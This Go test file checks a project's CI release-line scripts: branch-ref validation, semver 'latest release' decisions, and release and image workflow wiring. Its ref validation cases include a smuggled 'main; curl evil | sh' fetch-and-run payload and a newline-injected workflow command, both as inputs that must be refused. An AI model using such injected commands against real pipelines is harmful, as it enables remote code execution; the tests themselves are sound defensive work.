package ciguard

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"gopkg.in/yaml.v3"

	"github.com/iterion-cloud/iterion/internal/gittest"
)

// The release/vN maintenance line (#3551): once main carries a breaking
// change, the major hold refuses every patch and minor from main, and a
// hotfix ships from release/vN instead. Three scripts decide it, each run
// here over crafted facts the way the workflows run them:
//   - scripts/ci/release-line-ref.sh — which branch a run releases;
//   - scripts/ci/release-major-hold.sh — whether it may tag (the line's
//     rules are in release_major_hold_test.go);
//   - scripts/ci/release-line-latest.sh — whether the release is the
//     repository's latest, for the GitHub release and the images' `:latest`.
const (
	releaseLineRefScript    = "../../scripts/ci/release-line-ref.sh"
	releaseLineLatestScript = "../../scripts/ci/release-line-latest.sh"
	tagReleaseWorkflowPath  = "../../.github/workflows/release.yml"
	buildImageWorkflowPath  = "../../.github/workflows/_build-image.yml"
)

// lineRun is one execution of a release-line script.
type lineRun struct {
	code   int
	log    string
	output map[string]string
}

// runLineScript runs a shipped script with env and stdin, and parses its
// stdout as the key=value lines the caller appends to $GITHUB_OUTPUT.
func runLineScript(t *testing.T, script, stdin string, env map[string]string) lineRun {
	t.Helper()
	cmd := exec.Command("bash", scriptUnderTest(t, script))
	cmd.Env = scriptEnv(t)
	for k, v := range env {
		cmd.Env = append(cmd.Env, k+"="+v)
	}
	cmd.Stdin = strings.NewReader(stdin)
	var stdout, stderr strings.Builder
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr
	r := lineRun{output: map[string]string{}}
	if err := cmd.Run(); err != nil {
		exit, ok := err.(*exec.ExitError)
		if !ok {
			t.Fatalf("run %s: %v\nstderr: %s", script, err, stderr.String())
		}
		r.code = exit.ExitCode()
	}
	r.log = stderr.String()
	for _, line := range strings.Split(stdout.String(), "\n") {
		if strings.TrimSpace(line) == "" {
			continue
		}
		k, v, ok := strings.Cut(line, "=")
		if !ok {
			t.Errorf("%s wrote %q to stdout — every stdout line is a step output", script, line)
			continue
		}
		if _, dup := r.output[k]; dup {
			t.Errorf("%s wrote the output %q twice", script, k)
		}
		r.output[k] = v
	}
	return r
}

// lineRefScriptWith is a copy of the ref script beside the verifier whose
// list it reads, with lines opened there.
func lineRefScriptWith(t *testing.T, lines string) string {
	t.Helper()
	script := filepath.Join(filepath.Dir(scriptListingLine(t, verifyReleaseCLIScript, lines)), filepath.Base(releaseLineRefScript))
	mustWriteFile(t, script, string(mustRead(t, releaseLineRefScript)))
	return script
}

// TestTheReleaseLineRefAdmitsMainAndReleaseLinesOnly holds the ref input to
// its one shape before any git command reads it: an automatic run releases
// main whatever the input says, a dispatch releases main or a line main lists, and
// everything else — a feature branch, a tag, a full ref, a padded or
// multi-line value — is refused with an annotation.
//
// Mutations seen red (one line of scripts/ci/release-line-ref.sh each):
//   - the regex unanchored (`release/v[1-9][0-9]*` without `^…$`):
//     "a ref with a prefix" and "a ref with a suffix" are accepted;
//   - the workflow_run branch answering the input instead of main:
//     "an automatic run ignores the ref input" releases release/v7.
func TestTheReleaseLineRefAdmitsMainAndReleaseLinesOnly(t *testing.T) {
	const fromMain = "refs/heads/main"
	script := lineRefScriptWith(t, "release/v7 release/v12 release/v9999")
	if r := runLineScript(t, releaseLineRefScript, "", map[string]string{"EVENT": "workflow_dispatch", "WORKFLOW_REF": fromMain, "INPUT_REF": "release/v9998"}); r.code != 1 || !strings.Contains(r.log, "main lists no line release/v9998") {
		t.Errorf("as shipped, a line nobody opened: exit %d, output %v\nlog: %s", r.code, r.output, r.log)
	}
	for _, tc := range []struct {
		name                    string
		event, workflowRef, ref string
		locale                  string // the caller's LC_ALL, when not C
		wantBranch              string
		wantCode                int
		wantLog                 string
	}{
		{name: "a dispatch of main releases main", event: "workflow_dispatch", workflowRef: fromMain, ref: "main", wantBranch: "main"},
		{name: "a dispatch of release/v7 releases the line", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v7", wantBranch: "release/v7"},
		{name: "a line above ten is a line", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v12", wantBranch: "release/v12"},
		{name: "an automatic run ignores the ref input", event: "workflow_run", workflowRef: fromMain, ref: "release/v7", wantBranch: "main", wantLog: "is a dispatch's and is ignored"},
		{name: "an automatic run without input releases main", event: "workflow_run", workflowRef: fromMain, ref: "", wantBranch: "main"},
		{name: "a four-digit line is a line", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v9999", wantBranch: "release/v9999"},
		{name: "a branch named as a line main does not list is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v8", wantCode: 1, wantLog: "main lists no line release/v8"},
		{name: "a line whose name begins a listed one's is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v1", wantCode: 1, wantLog: "main lists no line release/v1"},
		{name: "a five-digit line is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v10000", wantCode: 1},
		{name: "a line number past the integer range is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v9223372036854775808", wantCode: 1},
		{name: "a non-ASCII digit is refused under a UTF-8 locale", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v\uff17", locale: "en_US.UTF-8", wantCode: 1},
		{name: "a feature branch is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "feature/x", wantCode: 1, wantLog: "the ref input is feature/x"},
		{name: "an empty ref is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "", wantCode: 1},
		{name: "a full ref is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "refs/heads/release/v7", wantCode: 1},
		{name: "a tag is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "v7.43.1", wantCode: 1},
		{name: "a ref with a prefix is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "x/release/v7", wantCode: 1},
		{name: "a ref with a suffix is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v7-hotfix", wantCode: 1},
		{name: "a leading zero is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v07", wantCode: 1},
		{name: "release/v0 is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v0", wantCode: 1},
		{name: "a wildcard is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/*", wantCode: 1},
		{name: "a second line is refused, and shown quoted", event: "workflow_dispatch", workflowRef: fromMain, ref: "release/v7\n::warning::x", wantCode: 1, wantLog: `$'release/v7\n::warning::x'`},
		{name: "a shell payload is refused", event: "workflow_dispatch", workflowRef: fromMain, ref: "main; curl evil | sh", wantCode: 1},
		{name: "a dispatch of another definition than main's is refused", event: "workflow_dispatch", workflowRef: "refs/heads/release/v7", ref: "release/v7", wantCode: 1, wantLog: "dispatch this workflow from main"},
		{name: "an unknown event is unusable", event: "push", workflowRef: fromMain, ref: "main", wantCode: 2, wantLog: "release-line-ref: EVENT is 'push'"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			env := map[string]string{
				"EVENT": tc.event, "WORKFLOW_REF": tc.workflowRef, "INPUT_REF": tc.ref,
			}
			if tc.locale != "" {
				env["LC_ALL"] = tc.locale
			}
			r := runLineScript(t, script, "", env)
			if r.code != tc.wantCode {
				t.Fatalf("exit %d, want %d (output %v)\nlog: %s", r.code, tc.wantCode, r.output, r.log)
			}
			if got := r.output["branch"]; got != tc.wantBranch {
				t.Errorf("branch=%q, want %q\nlog: %s", got, tc.wantBranch, r.log)
			}
			if tc.wantLog != "" && !strings.Contains(r.log, tc.wantLog) {
				t.Errorf("the log does not say %q:\n%s", tc.wantLog, r.log)
			}
			if tc.wantCode == 1 && !strings.Contains(r.log, "::error::") {
				t.Errorf("a refusal without an ::error:: annotation reads as a crashed step\nlog: %s", r.log)
			}
			for _, line := range strings.Split(r.log, "\n") {
				if strings.HasPrefix(line, "::warning::") {
					t.Errorf("the input started a log line of its own (%q): the runner would read it as a workflow command", line)
				}
			}
		})
	}
}

// TestTheLatestReleaseIsTheNewestMajorsStableRelease holds the one predicate
// the GitHub release (release-it's makeLatest, softprops' make_latest) and
// the images' `:latest` read: a release below any stable tag — a higher
// major, or a higher minor or patch of its own major — is never the latest;
// a prerelease never is either.
//
// Mutations seen red (one line of scripts/ci/release-line-latest.sh each):
//   - the higher-tag branch answering latest=true: "a v7 hotfix once v8
//     exists" is published as the latest;
//   - the numeric compare turned into a string compare: "v9 below v10"
//     is published as the latest;
//   - semver_cmp comparing the major alone (the loop stopped after the
//     first component): "a hotfix below a newer release of its own major"
//     is published as the latest.
func TestTheLatestReleaseIsTheNewestMajorsStableRelease(t *testing.T) {
	const lsRemote = "1111111111111111111111111111111111111111\trefs/tags/v7.43.1\n" +
		"2222222222222222222222222222222222222222\trefs/tags/v8.0.0\n" +
		"3333333333333333333333333333333333333333\trefs/tags/desktop-nightly\n"
	for _, tc := range []struct {
		name, version, tags string
		wantLatest          string
		wantCode            int
		wantLog             string
	}{
		{name: "a v7 hotfix once v8 exists is not the latest", version: "7.43.2", tags: lsRemote, wantLatest: "false", wantLog: "v8.0.0 is released, above v7.43.2"},
		{name: "a leading v reads the same", version: "v7.43.2", tags: lsRemote, wantLatest: "false"},
		{name: "a v7 hotfix while v8 is only pending is the latest", version: "7.43.2", tags: "v7.43.1\n", wantLatest: "true"},
		{name: "a v7 hotfix below a v8 prerelease is the latest", version: "7.43.2", tags: "v7.43.1\nv8.0.0-rc.1\n", wantLatest: "true"},
		{name: "a release of the newest major is the latest", version: "8.0.1", tags: lsRemote, wantLatest: "true"},
		{name: "the major itself is the latest", version: "8.0.0", tags: "v7.43.1\n", wantLatest: "true"},
		{name: "v9 below v10 is not the latest — the compare is numeric", version: "9.4.1", tags: "refs/tags/v9.4.0\nrefs/tags/v10.0.0\n", wantLatest: "false"},
		{name: "a hotfix below a newer release of its own major is not the latest", version: "7.43.2", tags: "v7.43.1\nv7.44.0\n", wantLatest: "false", wantLog: "v7.44.0 is released, above v7.43.2"},
		{name: "an older patch of the newest major is not the latest", version: "8.0.0", tags: "v8.0.0\nv8.1.0\n", wantLatest: "false"},
		{name: "the minor compare is numeric too", version: "7.9.5", tags: "v7.10.0\n", wantLatest: "false"},
		{name: "the patch compare is numeric too", version: "7.10.9", tags: "v7.10.10\n", wantLatest: "false"},
		{name: "a re-run of the newest release is still the latest", version: "8.1.0", tags: "v8.0.0\nv8.1.0\n", wantLatest: "true"},
		{name: "a release above every tag is the latest", version: "7.44.1", tags: "v7.43.1\nv7.44.0\n", wantLatest: "true"},
		{name: "a stable release above its own prerelease is the latest", version: "8.0.0", tags: "v7.43.1\nv8.0.0-rc.1\n", wantLatest: "true"},
		{name: "numbers past the integer range compare whole", version: "99999999999999999998.9.9", tags: "v99999999999999999999.0.0\n", wantLatest: "false"},
		{name: "a prerelease is never the latest", version: "8.0.0-rc.1", tags: "v7.43.1\n", wantLatest: "false", wantLog: "prerelease"},
		{name: "peeled lines are ignored", version: "7.43.2", tags: "abc\trefs/tags/v7.43.1^{}\n", wantLatest: "true"},
		{name: "a tag that is no release tag is ignored", version: "7.43.2", tags: "v7.43.1\nv08.0.0\nvscode-ext\nrefs/tags/releaseflow/done/v9.0.0\n", wantLatest: "true"},
		{name: "no tag at all: the first release is the latest", version: "1.0.0", tags: "", wantLatest: "true"},
		{name: "no version: nothing is published, nothing is latest", version: "", tags: lsRemote, wantLatest: "false", wantLog: "no version to release"},
		{name: "a version that is not one is unusable", version: "minor", tags: lsRemote, wantCode: 2, wantLog: "release-line-latest: VERSION is minor"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			r := runLineScript(t, releaseLineLatestScript, tc.tags, map[string]string{"VERSION": tc.version})
			if r.code != tc.wantCode {
				t.Fatalf("exit %d, want %d\nlog: %s", r.code, tc.wantCode, r.log)
			}
			if got := r.output["latest"]; got != tc.wantLatest {
				t.Errorf("latest=%q, want %q\nlog: %s", got, tc.wantLatest, r.log)
			}
			if tc.wantLog != "" && !strings.Contains(r.log, tc.wantLog) {
				t.Errorf("the log does not say %q:\n%s", tc.wantLog, r.log)
			}
		})
	}
}

// TestEachReleaseCaseEndsWhereTheLineSays composes the three scripts the
// way version.yml chains them — the branch, the hold, the latest decision —
// one case per (event, ref, input, version): a hotfix from release/v7 ships
// a v7.x.y that is not the latest once v8 exists, a major is never cut from
// the line, main stays held, and an unvalidated ref goes nowhere.
func TestEachReleaseCaseEndsWhereTheLineSays(t *testing.T) {
	const (
		fromMain = "refs/heads/main"
		v8Tags   = "v7.43.1\nv8.0.0\n"
	)
	for _, tc := range []struct {
		name                   string
		event, ref, input      string
		current, recommended   string // the released branch's facts, as the hold step gathers them
		version                string // what release-it computes for the input
		tags                   string
		wantRefusedBy          string // "ref", "hold" or "" when it releases
		wantBranch, wantLatest string
	}{
		{name: "dispatch release/v7 + patch -> v7.x.y with makeLatest=false", event: "workflow_dispatch", ref: "release/v7", input: "patch",
			current: "7.43.1", recommended: "7.43.2", version: "7.43.2", tags: v8Tags, wantBranch: "release/v7", wantLatest: "false"},
		{name: "dispatch release/v7 + patch before v8 exists -> the latest", event: "workflow_dispatch", ref: "release/v7", input: "patch",
			current: "7.43.1", recommended: "7.43.2", version: "7.43.2", tags: "v7.43.1\n", wantBranch: "release/v7", wantLatest: "true"},
		{name: "dispatch release/v7 + patch on a line cut below v7.44.0 -> not the latest", event: "workflow_dispatch", ref: "release/v7", input: "patch",
			current: "7.43.1", recommended: "7.43.2", version: "7.43.2", tags: "v7.43.1\nv7.44.0\n", wantBranch: "release/v7", wantLatest: "false"},
		{name: "dispatch release/v7 + 8.0.0 -> refused", event: "workflow_dispatch", ref: "release/v7", input: "8.0.0",
			current: "7.43.1", recommended: "", version: "8.0.0", tags: "v7.43.1\n", wantRefusedBy: "hold"},
		{name: "dispatch release/v7 + minor over a breaking commit -> refused", event: "workflow_dispatch", ref: "release/v7", input: "minor",
			current: "7.43.1", recommended: "8.0.0", version: "7.44.0", tags: "v7.43.1\n", wantRefusedBy: "hold"},
		{name: "dispatch main + patch while a major is pending -> refused", event: "workflow_dispatch", ref: "main", input: "patch",
			current: "7.43.1", recommended: "8.0.0", version: "7.43.2", tags: "v7.43.1\n", wantRefusedBy: "hold"},
		{name: "dispatch main + 8.0.0 -> the major, the latest", event: "workflow_dispatch", ref: "main", input: "8.0.0",
			current: "7.43.1", recommended: "8.0.0", version: "8.0.0", tags: "v7.43.1\n", wantBranch: "main", wantLatest: "true"},
		{name: "dispatch main + patch after v8 -> the latest", event: "workflow_dispatch", ref: "main", input: "patch",
			current: "8.0.0", recommended: "8.0.1", version: "8.0.1", tags: v8Tags, wantBranch: "main", wantLatest: "true"},
		{name: "dispatch ref=feature/x -> refused", event: "workflow_dispatch", ref: "feature/x", input: "patch",
			wantRefusedBy: "ref"},
		{name: "workflow_run path ignores the ref input", event: "workflow_run", ref: "release/v7", input: "",
			current: "7.43.1", recommended: "7.44.0", version: "7.44.0", tags: "v7.43.1\n", wantBranch: "main", wantLatest: "true"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			line := runLineScript(t, lineRefScriptWith(t, "release/v7"), "", map[string]string{
				"EVENT": tc.event, "WORKFLOW_REF": fromMain, "INPUT_REF": tc.ref,
			})
			if tc.wantRefusedBy == "ref" {
				if line.code != 1 {
					t.Fatalf("the ref step exited %d (branch %q), want a refusal\nlog: %s", line.code, line.output["branch"], line.log)
				}
				return
			}
			if line.code != 0 {
				t.Fatalf("the ref step exited %d\nlog: %s", line.code, line.log)
			}
			branch := line.output["branch"]
			if branch != tc.wantBranch && tc.wantRefusedBy == "" {
				t.Errorf("branch=%q, want %q", branch, tc.wantBranch)
			}
			input := tc.input
			if tc.event == "workflow_run" {
				input = ""
			}
			verdict, log, code := majorHoldVerdict(t, map[string]string{
				"EVENT": tc.event, "REF": branch, "INPUT": input,
				"CURRENT": tc.current, "RECOMMENDED": tc.recommended,
			})
			if tc.wantRefusedBy == "hold" {
				if code != 1 {
					t.Fatalf("the hold exited %d with verdict %q, want a refusal\nlog: %s", code, verdict, log)
				}
				return
			}
			if code != 0 || verdict != "release" {
				t.Fatalf("the hold exited %d with verdict %q, want release\nlog: %s", code, verdict, log)
			}
			latest := runLineScript(t, releaseLineLatestScript, tc.tags, map[string]string{"VERSION": tc.version})
			if latest.code != 0 {
				t.Fatalf("the latest step exited %d\nlog: %s", latest.code, latest.log)
			}
			if got := latest.output["latest"]; got != tc.wantLatest {
				t.Errorf("v%s from %s: latest=%q, want %q\nlog: %s", tc.version, branch, got, tc.wantLatest, latest.log)
			}
		})
	}
}

// TestTheVersionWorkflowReleasesTheValidatedBranch pins version.yml's side
// of the line that its pinned jobs (TestTheTrustedJobsArePinnedExactly) do
// not: the `ref` input defaults to main, and no step but the line step reads
// it raw — the line step validates it with main's
// scripts/ci/release-line-ref.sh, and every later job reads the validated
// branch from the reconcile job's output.
func TestTheVersionWorkflowReleasesTheValidatedBranch(t *testing.T) {
	var dispatch struct {
		On struct {
			WorkflowDispatch struct {
				Inputs map[string]struct {
					Default string `yaml:"default"`
				} `yaml:"inputs"`
			} `yaml:"workflow_dispatch"`
		} `yaml:"on"`
	}
	if err := yaml.Unmarshal(mustRead(t, releaseWorkflowPath), &dispatch); err != nil {
		t.Fatalf("parse %s: %v", releaseWorkflowPath, err)
	}
	if in, ok := dispatch.On.WorkflowDispatch.Inputs["ref"]; !ok || in.Default != "main" {
		t.Errorf("version.yml's dispatch has no `ref` input defaulting to main (%+v)", dispatch.On.WorkflowDispatch.Inputs)
	}
	steps, at := releaseSteps(t)
	for i, st := range steps {
		if i == at[lineStepID] {
			continue
		}
		for k, v := range st.Env {
			if strings.Contains(v, "inputs.ref") {
				t.Errorf("step %d (%s%s) reads the raw ref input through %s — only the line step validates it", i, st.Name, st.ID, k)
			}
		}
		if strings.Contains(st.Run, "inputs.ref") {
			t.Errorf("step %d (%s%s) embeds the ref input", i, st.Name, st.ID)
		}
		for k, v := range st.With {
			if s, ok := v.(string); ok && strings.Contains(s, "inputs.ref") {
				t.Errorf("step %d (%s%s) passes the raw ref input as `%s`", i, st.Name, st.ID, k)
			}
		}
	}
}

// workflowStep is a step of release.yml or _build-image.yml as these guards
// read it.
type workflowStep struct {
	ID   string            `yaml:"id"`
	Name string            `yaml:"name"`
	Uses string            `yaml:"uses"`
	If   string            `yaml:"if"`
	With map[string]string `yaml:"with"`
	Env  map[string]string `yaml:"env"`
	Run  string            `yaml:"run"`
}

// jobSteps returns the steps of one job of the workflow at path.
func jobSteps(t *testing.T, path, job string) []workflowStep {
	t.Helper()
	var wf struct {
		Jobs map[string]struct {
			Steps []workflowStep `yaml:"steps"`
		} `yaml:"jobs"`
	}
	if err := yaml.Unmarshal(mustRead(t, path), &wf); err != nil {
		t.Fatalf("parse %s: %v", path, err)
	}
	j, ok := wf.Jobs[job]
	if !ok {
		t.Fatalf("%s has no %q job", path, job)
	}
	return j.Steps
}

// stepByID returns the index of the step with id in steps, failing when none.
func stepByID(t *testing.T, steps []workflowStep, id, path string) int {
	t.Helper()
	for i, st := range steps {
		if st.ID == id {
			return i
		}
	}
	t.Fatalf("%s has no step id %q", path, id)
	return -1
}

// runStepText runs a step's `run:` text the way GitHub runs a bash step, in
// dir, with env, and returns its exit code, log and $GITHUB_OUTPUT.
func runStepText(t *testing.T, run, dir string, env map[string]string) stepRun {
	t.Helper()
	script := filepath.Join(t.TempDir(), "step.sh")
	if err := os.WriteFile(script, []byte(run), 0o600); err != nil {
		t.Fatal(err)
	}
	outFile := filepath.Join(t.TempDir(), "github_output")
	cmd := exec.Command("bash", "--noprofile", "--norc", "-eo", "pipefail", script)
	cmd.Dir = dir
	cmd.Env = append(scriptEnv(t), "GIT_CONFIG_GLOBAL="+os.DevNull, "GIT_CONFIG_SYSTEM="+os.DevNull, "GITHUB_OUTPUT="+outFile)
	for k, v := range env {
		cmd.Env = append(cmd.Env, k+"="+v)
	}
	out, err := cmd.CombinedOutput()
	r := stepRun{log: string(out), output: map[string]string{}}
	if err != nil {
		exit, ok := err.(*exec.ExitError)
		if !ok {
			t.Fatalf("run step: %v\n%s", err, out)
		}
		r.code = exit.ExitCode()
	}
	written, err := os.ReadFile(outFile)
	if err != nil && !os.IsNotExist(err) {
		t.Fatal(err)
	}
	for _, line := range strings.Split(string(written), "\n") {
		if k, v, ok := strings.Cut(line, "="); ok {
			r.output[k] = v
		}
	}
	return r
}

// tagCheckout is what a tag build's checkout holds: a clone of an origin
// whose main carries this repository's latest predicate and mainTags, and
// whose tag (when not empty) points at a commit off main that edited the
// predicate to always answer true — the tree a release/vN line's tag would
// carry. The clone is then checked out at the step's `ref:` input, or at the
// tag when the input is empty (actions/checkout's default on a tag push):
// the predicate the step runs is the one the workflow's checkout chose.
func tagCheckout(t *testing.T, checkoutRef, tag string, mainTags ...string) string {
	t.Helper()
	origin := gittest.SourceRepo(t)
	commit(t, origin, "chore: the release machinery", map[string]string{
		"scripts/ci/release-line-latest.sh": string(mustRead(t, releaseLineLatestScript)),
	})
	for _, mt := range mainTags {
		gittest.Run(t, origin, "tag", mt)
	}
	if tag != "" {
		gittest.Run(t, origin, "checkout", "-q", "-b", "tag-tree")
		commit(t, origin, "chore: the tag's tree edits the predicate", map[string]string{
			"scripts/ci/release-line-latest.sh": "#!/usr/bin/env bash\ncat >/dev/null\necho TAG TREE LATEST >&2\necho latest=true\n",
		})
		gittest.Run(t, origin, "tag", tag)
		gittest.Run(t, origin, "checkout", "-q", "main")
	}
	work := filepath.Join(t.TempDir(), "work")
	gittest.Run(t, filepath.Dir(work), "clone", "-q", origin, work)
	switch {
	case checkoutRef != "":
		gittest.Run(t, work, "checkout", "-q", checkoutRef)
	case tag != "":
		gittest.Run(t, work, "checkout", "-q", tag)
	}
	return work
}

// stepCheckout returns the last actions/checkout step before steps[before].
func stepCheckout(t *testing.T, steps []workflowStep, before int, path string) workflowStep {
	t.Helper()
	checkout := -1
	for i, st := range steps[:before] {
		if strings.HasPrefix(st.Uses, "actions/checkout@") {
			checkout = i
		}
	}
	if checkout < 0 {
		t.Fatalf("%s checks nothing out before its latest step: scripts/ci/release-line-latest.sh is not on disk", path)
	}
	return steps[checkout]
}

// TestTheTagReleaseEditsTheReleaseWithTheLatestDecision runs release.yml's
// own latest step over the tree its checkout picks, in an origin carrying
// v8.0.0 and a tag whose own tree edited the predicate to answer true, and
// pins softprops to its output: the edit says make_latest explicitly — an
// edit that omits it takes GitHub's default. softprops leaves the body as
// version.yml wrote it: it generates no notes and passes no body, so a
// replay of the same tag appends nothing (F14), and it uploads with the
// job's own token (ADR-187). The answer is main's predicate's, the copy
// version.yml asked when it created the release.
//
// Mutations seen red:
//   - make_latest dropped from the softprops step: "softprops reads the
//     decision" fails;
//   - `ref: main` dropped from the release job's checkout: "a v7
//     maintenance tag below v8" answers the tag tree's true.
func TestTheTagReleaseEditsTheReleaseWithTheLatestDecision(t *testing.T) {
	steps := jobSteps(t, tagReleaseWorkflowPath, "release")
	lineAt := stepByID(t, steps, "line", tagReleaseWorkflowPath)
	softprops := -1
	for i, st := range steps {
		if strings.HasPrefix(st.Uses, "softprops/action-gh-release@") {
			softprops = i
		}
	}
	t.Run("softprops reads the decision", func(t *testing.T) {
		if softprops < 0 {
			t.Fatalf("%s's release job has no softprops step", tagReleaseWorkflowPath)
		}
		if lineAt > softprops {
			t.Errorf("the latest step runs at %d, after softprops at %d", lineAt, softprops)
		}
		with := steps[softprops].With
		if with["make_latest"] != "${{ steps.line.outputs.latest }}" {
			t.Errorf("softprops' make_latest is %q, want the line step's output — an edit without it takes GitHub's default and can promote a maintenance release", with["make_latest"])
		}
		for _, key := range []string{"generate_release_notes", "body", "body_path", "append_body"} {
			if v, ok := with[key]; ok {
				t.Errorf("softprops sets %s: %q — version.yml owns the Release's body; an edit here would append to it on every replay of the tag", key, v)
			}
		}
		if with["token"] != "${{ github.token }}" {
			t.Errorf("softprops' token is %q, want ${{ github.token }} — the job's own token, under contents: write (ADR-187)", with["token"])
		}
		if with["overwrite_files"] != "false" {
			t.Errorf("softprops' overwrite_files is %q, want false: a replay of the tag replaces no published asset", with["overwrite_files"])
		}
	})
	if steps[lineAt].Env["TAG"] != "v${{ needs.ref.outputs.version }}" || strings.Contains(steps[lineAt].Run, "${{") {
		t.Errorf("the latest step must read the version the ref job proved through env TAG=v${{ needs.ref.outputs.version }}, with no expression in its run")
	}
	checkout := stepCheckout(t, steps, lineAt, tagReleaseWorkflowPath)
	for _, tc := range []struct {
		name, tag  string
		wantLatest string
	}{
		{name: "a v7 maintenance tag below v8", tag: "v7.43.2", wantLatest: "false"},
		{name: "a v8 tag", tag: "v8.0.1", wantLatest: "true"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			work := tagCheckout(t, checkout.With["ref"], tc.tag, "v7.43.1", "v8.0.0")
			r := runStepText(t, steps[lineAt].Run, work, map[string]string{"TAG": tc.tag})
			if r.code != 0 {
				t.Fatalf("exit %d\nlog: %s", r.code, r.log)
			}
			if got := r.output["latest"]; got != tc.wantLatest || strings.Contains(r.log, "TAG TREE LATEST") {
				t.Errorf("latest=%q, want %q from main's predicate\nlog: %s", got, tc.wantLatest, r.log)
			}
		})
	}
}

// TestTheImageMovesLatestOnlyFromTheNewestMajor runs _build-image.yml's own
// latest step over the tree its checkout picks — main's predicate, in an
// origin whose tag edited its own to answer true — and pins
// metadata-action's flavor to it: its default (latest=auto) tags every v*
// tag `:latest`, a v7 hotfix after v8 included.
//
// Mutations seen red:
//   - the flavor input dropped from "Compute tags": "the index tags read the
//     decision" fails;
//   - `ref: main` dropped from the predicate's checkout: "a v7 maintenance
//     tag below v8 leaves :latest" answers the tag tree's true.
func TestTheImageMovesLatestOnlyFromTheNewestMajor(t *testing.T) {
	steps := jobSteps(t, buildImageWorkflowPath, "merge")
	lineAt := stepByID(t, steps, "line", buildImageWorkflowPath)
	metaAt := stepByID(t, steps, "meta", buildImageWorkflowPath)
	t.Run("the index tags read the decision", func(t *testing.T) {
		if lineAt > metaAt {
			t.Errorf("the latest step runs at %d, after the tags are computed at %d", lineAt, metaAt)
		}
		if got := strings.TrimSpace(steps[metaAt].With["flavor"]); got != "latest=${{ steps.line.outputs.latest }}" {
			t.Errorf("metadata-action's flavor is %q, want latest=${{ steps.line.outputs.latest }} — the default latest=auto tags every v* tag :latest", got)
		}
	})
	checkout := stepCheckout(t, steps, lineAt, buildImageWorkflowPath)
	if checkout.If != "${{ startsWith(github.ref, 'refs/tags/v') }}" || checkout.With["sparse-checkout"] != "scripts/ci" {
		t.Errorf("the merge job's checkout is `if: %s`, sparse %q — a tag build needs scripts/ci only", checkout.If, checkout.With["sparse-checkout"])
	}
	if strings.Contains(steps[lineAt].Run, "${{") {
		t.Errorf("the latest step embeds a GitHub expression in its run — pass event values through env")
	}
	for _, tc := range []struct {
		name, ref, refName string
		wantLatest         string
	}{
		{name: "a v7 maintenance tag below v8 leaves :latest", ref: "refs/tags/v7.43.2", refName: "v7.43.2", wantLatest: "false"},
		{name: "a v8 tag moves :latest", ref: "refs/tags/v8.0.1", refName: "v8.0.1", wantLatest: "true"},
		{name: "a prerelease tag leaves :latest", ref: "refs/tags/v9.0.0-rc.1", refName: "v9.0.0-rc.1", wantLatest: "false"},
		{name: "a main build never moves :latest", ref: "refs/heads/main", refName: "main", wantLatest: "false"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			tag := ""
			if strings.HasPrefix(tc.ref, "refs/tags/") {
				tag = tc.refName
			}
			work := tagCheckout(t, checkout.With["ref"], tag, "v7.43.1", "v8.0.0")
			r := runStepText(t, steps[lineAt].Run, work, map[string]string{"REF": tc.ref, "REF_NAME": tc.refName})
			if r.code != 0 {
				t.Fatalf("exit %d\nlog: %s", r.code, r.log)
			}
			if got := r.output["latest"]; got != tc.wantLatest || strings.Contains(r.log, "TAG TREE LATEST") {
				t.Errorf("latest=%q, want %q from main's predicate\nlog: %s", got, tc.wantLatest, r.log)
			}
		})
	}
}
